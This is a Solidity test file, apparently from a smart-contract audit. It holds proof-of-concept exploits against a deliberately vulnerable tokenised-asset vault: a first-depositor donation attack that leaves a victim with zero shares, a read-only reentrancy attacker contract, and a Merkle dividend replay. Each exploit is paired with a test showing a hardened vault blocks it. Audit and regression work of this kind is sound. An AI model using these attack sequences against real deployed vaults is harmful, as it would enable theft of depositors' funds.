// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

import {MockHookableUSDC, IWithdrawalHook, VulnerableRwaVault} from "../src/VulnerableRwaVault.sol";
import {HardenedRwaVault} from "../src/HardenedRwaVault.sol";

interface Vm {
    function prank(address msgSender) external;
    function startPrank(address msgSender) external;
    function stopPrank() external;
    function expectRevert() external;
    function expectRevert(bytes4 revertData) external;
    function chainId(uint256 newChainId) external;
}

/// @notice Reentrant attacker probing oracle `getSharePriceWad()` mid-redemption callback
contract ReadOnlyReentrantAttacker is IWithdrawalHook {
    VulnerableRwaVault public vulnVault;
    HardenedRwaVault public safeVault;
    uint256 public observedManipulatedPriceWad;
    bool public probeHardened;
    bool public hardenedRevertedAsExpected;

    constructor(VulnerableRwaVault _vuln, HardenedRwaVault _safe) {
        vulnVault = _vuln;
        safeVault = _safe;
    }

    function setProbeHardened(bool enabled) external {
        probeHardened = enabled;
    }

    function onBeforeAssetReceive(address, uint256) external override {
        if (!probeHardened) {
            observedManipulatedPriceWad = vulnVault.getSharePriceWad();
        } else {
            try safeVault.getSharePriceWad() returns (uint256) {
                hardenedRevertedAsExpected = false;
            } catch {
                hardenedRevertedAsExpected = true;
            }
        }
    }
}

contract RwaVaultAuditPoCTest {
    Vm private constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));

    address private constant ATTACKER = address(0xBEEF);
    address private constant VICTIM   = address(0xCAFE);
    address private constant ALICE    = address(0xA11CE);
    address private constant BOB      = address(0xB0B);

    MockHookableUSDC private token;
    VulnerableRwaVault private vuln;
    HardenedRwaVault private safe;

    function setUp() public {
        token = new MockHookableUSDC();
        vuln = new VulnerableRwaVault(token);
        safe = new HardenedRwaVault(token);

        safe.setComplianceStatus(ATTACKER, true);
        safe.setComplianceStatus(VICTIM, true);
        safe.setComplianceStatus(ALICE, true);
        safe.setComplianceStatus(BOB, true);
    }

    /// @notice [C-01 PoC] Proves first-depositor 1-wei seed + 10,000 USDC donation rounds victim shares to 0
    function testExploit_C01_FirstDepositorInflationStealsVictimFunds() public {
        uint256 victimDeposit = 10_000e6;
        token.mint(ATTACKER, victimDeposit + 1);
        token.mint(VICTIM, victimDeposit);

        // 1. Attacker seeds empty vault with 1 wei and receives 1 share
        vm.startPrank(ATTACKER);
        token.approve(address(vuln), type(uint256).max);
        uint256 attackerShares = vuln.deposit(1);
        require(attackerShares == 1, "expected 1 share");

        // 2. Attacker donates 10,000e6 directly to vault before victim's tx lands
        token.transfer(address(vuln), victimDeposit);
        vm.stopPrank();

        // 3. Victim deposits 10,000e6 -> (10_000e6 * 1) / (10_000e6 + 1) == 0 shares!!
        vm.startPrank(VICTIM);
        token.approve(address(vuln), victimDeposit);
        uint256 victimShares = vuln.deposit(victimDeposit);
        vm.stopPrank();

        require(victimShares == 0, "PoC: victim must receive 0 shares");

        // 4. Attacker redeems 1 share and sweeps 100% of both deposits (20,000e6 + 1)!
        vm.prank(ATTACKER);
        uint256 stolenOut = vuln.redeem(1);
        require(stolenOut == 2 * victimDeposit + 1, "PoC: attacker drained victim principal");
    }

    /// @notice [C-01 Mitigation] Proves virtual shares/assets + internal accounting defeats donation attack
    function testMitigation_C01_HardenedVaultDefeatsInflationAttack() public {
        uint256 victimDeposit = 10_000e6;
        token.mint(ATTACKER, victimDeposit + 1);
        token.mint(VICTIM, victimDeposit);

        vm.startPrank(ATTACKER);
        token.approve(address(safe), type(uint256).max);
        safe.deposit(1);
        // Direct donation is completely ignored by `accountedAssets` AND diluted 1000x by virtual shares!
        token.transfer(address(safe), victimDeposit);
        vm.stopPrank();

        vm.startPrank(VICTIM);
        token.approve(address(safe), victimDeposit);
        uint256 victimShares = safe.deposit(victimDeposit);
        uint256 recoveredAssets = safe.redeem(victimShares);
        vm.stopPrank();

        // Victim preserves >= 99.9999% of principal (loses 0 to attacker's donation!)
        require(recoveredAssets >= victimDeposit - 1, "Mitigation: victim principal preserved");
    }

    /// @notice [H-01 PoC & Mitigation] Proves read-only reentrancy inflates share price 2x on VulnerableVault,
    ///         while EIP-1153 transient storage (`tload`/`tstore`) blocks mid-callback oracle reads on HardenedVault
    function testExploitAndMitigation_H01_ReadOnlyReentrancyAndEip1153Lock() public {
        ReadOnlyReentrantAttacker attackerContract = new ReadOnlyReentrantAttacker(vuln, safe);
        safe.setComplianceStatus(address(attackerContract), true);
        token.setHookEnabled(address(attackerContract), true);

        // Seed honest liquidity (1,000 USDC) + attacker liquidity (1,000 USDC)
        token.mint(ALICE, 2_000e6);
        token.mint(address(attackerContract), 2_000e6);

        vm.startPrank(ALICE);
        token.approve(address(vuln), type(uint256).max);
        vuln.deposit(1_000e6);
        vm.stopPrank();

        vm.startPrank(address(attackerContract));
        token.approve(address(vuln), type(uint256).max);
        uint256 sh = vuln.deposit(1_000e6);
        require(vuln.getSharePriceWad() == 1e18, "baseline price 1.0");

        // Redeem triggers token hook BEFORE cachedManagedAssets updates -> oracle reports 2.0x (2e18)!
        vuln.redeem(sh);
        vm.stopPrank();
        require(attackerContract.observedManipulatedPriceWad() == 2e18, "PoC: 2x inflated oracle price observed");

        // Now verify HardenedRwaVault blocks mid-callback getSharePriceWad() via EIP-1153 transient lock
        vm.startPrank(ALICE);
        token.approve(address(safe), type(uint256).max);
        safe.deposit(1_000e6);
        vm.stopPrank();

        vm.startPrank(address(attackerContract));
        token.approve(address(safe), type(uint256).max);
        uint256 safeSh = safe.deposit(1_000e6);
        vm.stopPrank();

        attackerContract.setProbeHardened(true);
        vm.prank(address(attackerContract));
        safe.redeem(safeSh);

        require(attackerContract.hardenedRevertedAsExpected(), "Mitigation: EIP-1153 blocked read-only reentrancy");
    }

    /// @notice [H-02 PoC & Mitigation] Proves vulnerable Merkle dividend can be replayed repeatedly within/across epochs,
    ///         while HardenedRwaVault enforces chainid + vault + epoch + bitmap nullifier
    function testExploitAndMitigation_H02_MerkleDividendReplay() public {
        token.mint(address(vuln), 1_000e6);
        bytes32 leafA = keccak256(abi.encodePacked(ALICE, uint256(250e6)));
        bytes32 leafB = keccak256(abi.encodePacked(BOB, uint256(250e6)));
        bytes32 vulnRoot = _hashPair(leafA, leafB);
        vuln.setDistributionRoot(1, vulnRoot);

        bytes32[] memory proof = new bytes32[](1);
        proof[0] = leafB;

        // Alice drains vault 4x in a row with the exact same Merkle proof!
        for (uint256 i = 0; i < 4; ++i) {
            vm.prank(ALICE);
            vuln.claimDividend(250e6, proof);
        }
        require(token.balanceOf(ALICE) == 1_000e6, "PoC: Alice drained entire 1000 USDC dividend pool");

        // Verify HardenedRwaVault blocks double-claim AND blocks cross-chain replay
        token.mint(address(this), 1_000e6);
        token.approve(address(safe), 1_000e6);
        bytes32 sLeaf0 = safe.computePayoutLeaf(1, 0, BOB, 250e6);
        bytes32 sLeaf1 = safe.computePayoutLeaf(1, 1, VICTIM, 250e6);
        bytes32 safeRoot = _hashPair(sLeaf0, sLeaf1);
        safe.setEpochRoot(1, safeRoot, 500e6);

        bytes32[] memory sProof = new bytes32[](1);
        sProof[0] = sLeaf1;

        vm.prank(BOB);
        safe.claimPayout(1, 0, BOB, 250e6, sProof);
        require(token.balanceOf(BOB) == 250e6, "Bob valid claim succeeded");

        // Replay attempt reverts with AlreadyClaimed
        vm.prank(BOB);
        vm.expectRevert();
        safe.claimPayout(1, 0, BOB, 250e6, sProof);

        // Hard-fork / cross-chain replay attempt on Victim's unclaimed proof also reverts
        vm.chainId(42161);
        vm.prank(VICTIM);
        vm.expectRevert(HardenedRwaVault.InvalidMerkleProof.selector);
        safe.claimPayout(1, 1, VICTIM, 250e6, _singleProof(sLeaf0));
    }

    /// @notice Stateful Fuzz Test (256 runs): Verifies rounding never lets a depositor withdraw more than deposited
    function testFuzz_NoValueExtractionViaRounding(uint64 seedAmt, uint64 donationAmt, uint64 userAmt) public {
        uint256 a = uint256(seedAmt) % 1_000_000e6 + 1_000;
        uint256 d = uint256(donationAmt) % 1_000_000e6;
        uint256 u = uint256(userAmt) % 1_000_000e6 + 1_000;

        token.mint(ATTACKER, a + d);
        token.mint(VICTIM, u);

        vm.startPrank(ATTACKER);
        token.approve(address(safe), type(uint256).max);
        safe.deposit(a);
        if (d > 0) token.transfer(address(safe), d);
        vm.stopPrank();

        vm.startPrank(VICTIM);
        token.approve(address(safe), u);
        uint256 sh = safe.deposit(u);
        uint256 out = safe.redeem(sh);
        vm.stopPrank();

        require(out <= u, "Fuzz invariant: user cannot extract excess vault value");
        require(u - out <= 2, "Fuzz invariant: max rounding dust <= 2 units");
    }

    function _hashPair(bytes32 a, bytes32 b) internal pure returns (bytes32) {
        return a <= b ? keccak256(abi.encodePacked(a, b)) : keccak256(abi.encodePacked(b, a));
    }

    function _singleProof(bytes32 sibling) internal pure returns (bytes32[] memory p) {
        p = new bytes32[](1);
        p[0] = sibling;
    }
}
